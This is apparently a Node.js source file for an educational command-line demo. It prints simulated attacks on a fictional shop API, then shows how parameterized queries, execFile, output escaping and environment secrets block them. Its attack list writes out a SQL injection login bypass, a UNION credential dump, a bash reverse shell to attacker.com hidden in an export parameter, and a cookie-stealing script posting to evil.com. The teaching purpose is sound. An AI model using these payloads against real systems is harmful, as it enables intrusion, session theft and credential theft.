"use strict";

const fs   = require("fs");
const path = require("path");
const { analyzeFile } = require("./scanner");

// ─── Live Attack vs Defense Battle Simulator ─────────────────────────────────
// EDUCATIONAL USE ONLY.
// Simulates real HTTP attack requests hitting a vulnerable API in real time.
// Press [D] at any point to deploy the defender — watch the same attacks blocked.

// ─── Colour helpers ──────────────────────────────────────────────────────────
const C = {
  red:     s => `\x1b[31m${s}\x1b[0m`,
  green:   s => `\x1b[32m${s}\x1b[0m`,
  yellow:  s => `\x1b[33m${s}\x1b[0m`,
  cyan:    s => `\x1b[36m${s}\x1b[0m`,
  magenta: s => `\x1b[35m${s}\x1b[0m`,
  bold:    s => `\x1b[1m${s}\x1b[0m`,
  dim:     s => `\x1b[2m${s}\x1b[0m`,
  bgRed:   s => `\x1b[41;37m${s}\x1b[0m`,
  bgGreen: s => `\x1b[42;30m${s}\x1b[0m`,
};

function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

function ts() {
  return C.dim(`[${new Date().toTimeString().slice(0, 8)}]`);
}

// ─── Wait for a specific keypress ────────────────────────────────────────────
function waitForKey(keys) {
  return new Promise(resolve => {
    const handler = data => {
      const k = data.toString().toLowerCase();
      if (k === "\u0003") { process.stdin.setRawMode(false); process.exit(0); }
      if (keys.includes(k)) {
        process.stdin.removeListener("data", handler);
        resolve(k);
      }
    };
    process.stdin.on("data", handler);
  });
}

// ─── Attack definitions ───────────────────────────────────────────────────────
// Each entry describes one attack:
//   delay    ms to wait before this attack fires
//   req      what shows as the incoming request
//   body     optional request body shown below
//   vuln     what the vulnerable app returns (phase 1)
//   safe     what the defended app returns  (phase 2)
const ATTACKS = [
  {
    delay: 800,
    label: "SQL INJECTION — AUTH BYPASS",
    req:   "POST /auth/login",
    body:  `{ "email": "' OR '1'='1' --",  "password": "anything" }`,
    vuln:  { code: "200 OK",   color: C.red,   msg: "✗  Logged in as admin@shopcore.io  (role: admin)  — no password used" },
    safe:  { code: "401 FAIL", color: C.green, msg: "✅  Parameterized query: WHERE email = $1 — injection string treated as literal text" },
  },
  {
    delay: 1300,
    label: "SQL INJECTION — DATA DUMP",
    req:   "GET /products/search",
    body:  `q=' UNION SELECT id,email,password_hash,role FROM users --`,
    vuln:  { code: "200 OK",   color: C.red,   msg: "✗  1,847 user records returned  [emails + MD5 hashes + roles]" },
    safe:  { code: "400 FAIL", color: C.green, msg: "✅  WAF: UNION SELECT pattern blocked before reaching database" },
  },
  {
    delay: 900,
    label: "HARDCODED SECRET — JWT FORGERY",
    req:   "LOCAL  jwt.sign({ id:1, role:'admin' }, 'shopcore_jwt_secret_key_2024_v3')",
    body:  null,
    vuln:  { code: "200 OK",   color: C.red,   msg: "✗  Forged admin token accepted by requireAdmin() on every protected route" },
    safe:  { code: "401 FAIL", color: C.green, msg: "✅  JWT secret rotated and moved to process.env — old signatures invalid" },
  },
  {
    delay: 1600,
    label: "COMMAND INJECTION — REVERSE SHELL",
    req:   "POST /admin/export-report",
    body:  `{ "format": "csv; bash -i >& /dev/tcp/attacker.com/4444 0>&1" }`,
    vuln:  { code: "200 OK",   color: C.red,   msg: "✗  Shell opened  →  www-data@shopcore-prod:~$  (full server access)" },
    safe:  { code: "400 FAIL", color: C.green, msg: "✅  execFile() with args array — semicolon and shell operators are inert" },
  },
  {
    delay: 1000,
    label: "REFLECTED XSS — SESSION HIJACK",
    req:   "GET /admin/dashboard",
    body:  `greeting=<script>fetch('https://evil.com?c='+document.cookie)</script>`,
    vuln:  { code: "200 OK",   color: C.red,   msg: "✗  Script executed in admin browser — session cookie sent to attacker" },
    safe:  { code: "200 OK",   color: C.green, msg: "✅  escapeHtml(): <script> rendered as &lt;script&gt; — browser never executes it" },
  },
  {
    delay: 700,
    label: "HARDCODED SECRET — STRIPE KEY ABUSE",
    req:   "API  curl https://api.stripe.com/v1/charges  -u sk_live_51NxzABC...",
    body:  `amount=75000  currency=usd  customer=cus_existing`,
    vuln:  { code: "200 OK",   color: C.red,   msg: "✗  $750 charged to real customer card  (key found in git clone in 1 second)" },
    safe:  { code: "401 FAIL", color: C.green, msg: "✅  Key in process.env — git repo contains only process.env.STRIPE_SECRET_KEY" },
  },
];

// ─── Defender patches ─────────────────────────────────────────────────────────
const PATCHES = [
  "SQL injection     →  parameterized queries  db.query(sql, [params])",
  "Command injection →  execFile() with args array, not exec() with string",
  "XSS               →  escapeHtml() wrapping all user-controlled output",
  "Hardcoded secrets →  extracted to process.env  (.env excluded from git)",
  "JWT secret        →  rotated — all existing tokens invalidated",
  "MD5 passwords     →  bcrypt.hashSync(password, 12) replacing MD5",
];

// ─── Stats tracker ────────────────────────────────────────────────────────────
const stats = { total: 0, succeeded: 0, blocked: 0 };

function printDivider(char = "─", n = 64) {
  console.log(C.dim("  " + char.repeat(n)));
}

async function printRequest(attack) {
  stats.total++;
  const shortReq = attack.req.length > 72 ? attack.req.slice(0, 72) + "…" : attack.req;
  console.log(`\n  ${ts()} ${C.cyan("→")} ${C.bold(shortReq)}`);
  if (attack.body) {
    const shortBody = attack.body.length > 72 ? attack.body.slice(0, 72) + "…" : attack.body;
    console.log(`  ${C.dim("           ")} ${C.dim(shortBody)}`);
  }
  await sleep(380);
}

async function printVulnResponse(attack) {
  stats.succeeded++;
  const r = attack.vuln;
  console.log(`  ${ts()} ${C.red("←")} ${C.bgRed(` ${r.code} `)}  ${C.red(C.bold(r.msg))}`);
}

async function printSafeResponse(attack) {
  stats.blocked++;
  const r = attack.safe;
  console.log(`  ${ts()} ${C.green("←")} ${C.bgGreen(` ${r.code} `)}  ${C.green(r.msg)}`);
}

// ─── Deploy defender animation ────────────────────────────────────────────────
async function deployDefender() {
  console.log("\n");
  printDivider("═");
  console.log(C.bold(C.green("  🛡  DEFENDER ACTIVATED — deploying security patches")));
  printDivider("═");
  console.log();
  for (const patch of PATCHES) {
    await sleep(380);
    console.log(C.green(`     ✅  ${patch}`));
  }
  console.log();
  console.log(C.green(C.bold("  All patches applied. Monitoring for attacks...\n")));
  printDivider("═");
  await sleep(700);
}

// ─── Main battle loop ─────────────────────────────────────────────────────────
async function runBattle() {
  // Guard: refuse if target has already been fixed (0 critical/high findings)
  // Check both global install dir and cwd (handles old global installs)
  const appPath = [__dirname, process.cwd()]
    .map(r => path.join(r, "target", "app.js"))
    .find(p => fs.existsSync(p));
  if (appPath) {
    const findings = analyzeFile(appPath);
    const criticalHigh = findings.filter(f => f.severity === "CRITICAL" || f.severity === "HIGH").length;
    if (criticalHigh === 0) {
      console.log("\n  ⚠   The target app has already been secured — amxsec scan shows 0 critical/high issues.");
      console.log("      Running battle now would show Phase 1 attacks 'succeeding' on patched code,");
      console.log("      which would be misleading.\n");
      console.log("      Restore the vulnerable version first:");
      console.log("        amxsec revert\n");
      console.log("      Then run the battle again:");
      console.log("        amxsec battle\n");
      process.exit(0);
    }
  }

  // Enable raw key input
  try {
    process.stdin.setRawMode(true);
  } catch {
    // setRawMode not supported (e.g. piped input) — continue without it
  }
  process.stdin.resume();
  process.stdin.setEncoding("utf8");

  // Ctrl+C always exits
  process.stdin.on("data", k => {
    if (k === "\u0003") { console.log("\n  Exiting.\n"); process.exit(0); }
  });

  console.clear();
  console.log(C.bold(C.red(
    "  ╔═══════════════════════════════════════════════════════════════╗\n" +
    "  ║       💣  LIVE ATTACK vs 🛡  DEFENSE  —  amxsec battle        ║\n" +
    "  ║       All requests are simulated  •  educational only         ║\n" +
    "  ╚═══════════════════════════════════════════════════════════════╝"
  )));
  console.log(C.dim("\n  Target: ShopCore API  •  6 attack vectors  •  no defenses yet"));
  console.log(C.yellow("\n  Press [D] to activate the defender at any time."));
  console.log(C.dim("  Press [Q] or Ctrl+C to quit.\n"));
  printDivider();

  // ── PHASE 1 — Attacker runs free ────────────────────────────────────────────
  console.log(C.red(C.bold("\n  ⚡ PHASE 1 — ATTACKER ONLINE  (defender offline)\n")));

  let defenderTriggered = false;
  let defenderResolver  = null;

  const defenderPromise = new Promise(resolve => { defenderResolver = resolve; });

  // Listen for D key in background
  const keyHandler = data => {
    const k = data.toString().toLowerCase();
    if (k === "q") { console.log("\n  Exiting.\n"); process.exit(0); }
    if (k === "d" && !defenderTriggered) {
      defenderTriggered = true;
      defenderResolver();
    }
  };
  process.stdin.on("data", keyHandler);

  // Run phase 1 attacks
  for (const attack of ATTACKS) {
    await sleep(attack.delay);

    // Check if D was pressed mid-wave
    if (defenderTriggered) break;

    await printRequest(attack);
    await printVulnResponse(attack);

    console.log(C.dim(`             Attack type: ${attack.label}`));
  }

  // If D hasn't been pressed yet, prompt and wait
  if (!defenderTriggered) {
    printDivider();
    console.log(C.red(`\n  ⚠  Phase 1 done — ${stats.succeeded} attacks succeeded out of ${stats.total} attempts\n`));
    process.stdout.write(C.yellow("  Press [D] to deploy the defender and see what changes  "));

    // Blinking dots while waiting
    const blink = setInterval(() => process.stdout.write(C.yellow(".")), 500);
    await defenderPromise;
    clearInterval(blink);
    console.log();
  }

  // ── DEPLOY DEFENDER ─────────────────────────────────────────────────────────
  await deployDefender();
  process.stdin.removeListener("data", keyHandler);

  // ── PHASE 2 — Same attacks, defender active ──────────────────────────────────
  console.log(C.green(C.bold("\n  🛡 PHASE 2 — ATTACKER RETRYING  (defender active)\n")));

  const phase1Succeeded = stats.succeeded;
  const phase1Total     = stats.total;

  for (const attack of ATTACKS) {
    await sleep(Math.floor(attack.delay * 0.65)); // attacker tries harder/faster
    await printRequest(attack);
    await printSafeResponse(attack);
    console.log(C.dim(`             Attack type: ${attack.label}`));
  }

  // ── FINAL SCOREBOARD ─────────────────────────────────────────────────────────
  const phase2Blocked = stats.blocked;

  console.log("\n");
  printDivider("═");
  console.log(C.bold("  📊  BATTLE RESULTS"));
  printDivider("═");
  console.log(`  Phase 1 — No defender`);
  console.log(`    Attacks fired   : ${phase1Total}`);
  console.log(`    ${C.red(C.bold(`Succeeded        : ${phase1Succeeded}`))}   ← every one worked`);
  console.log();
  console.log(`  Phase 2 — Defender active`);
  console.log(`    Attacks fired   : ${ATTACKS.length}`);
  console.log(`    ${C.green(C.bold(`Blocked          : ${phase2Blocked}`))}   ← every one stopped`);
  console.log(`    Succeeded       : 0`);
  printDivider("═");
  console.log();
  console.log(C.bold("  Same attacker. Same payloads. Same API."));
  console.log(C.bold("  The only difference:"));
  console.log(C.green("    • db.query(sql, [params])  instead of string concatenation"));
  console.log(C.green("    • execFile(cmd, args[])    instead of exec(string)"));
  console.log(C.green("    • escapeHtml(userInput)    before inserting into HTML"));
  console.log(C.green("    • process.env.SECRET       instead of hardcoded keys"));
  console.log();
  console.log(C.dim("  These are not complex changes. They are single-line fixes."));
  console.log(C.dim("  The vulnerability is never in the feature — it is in how"));
  console.log(C.dim("  user data flows into SQL, shell commands, HTML, and config.\n"));

  process.stdin.setRawMode(false);
  process.exit(0);
}

module.exports = { runBattle };
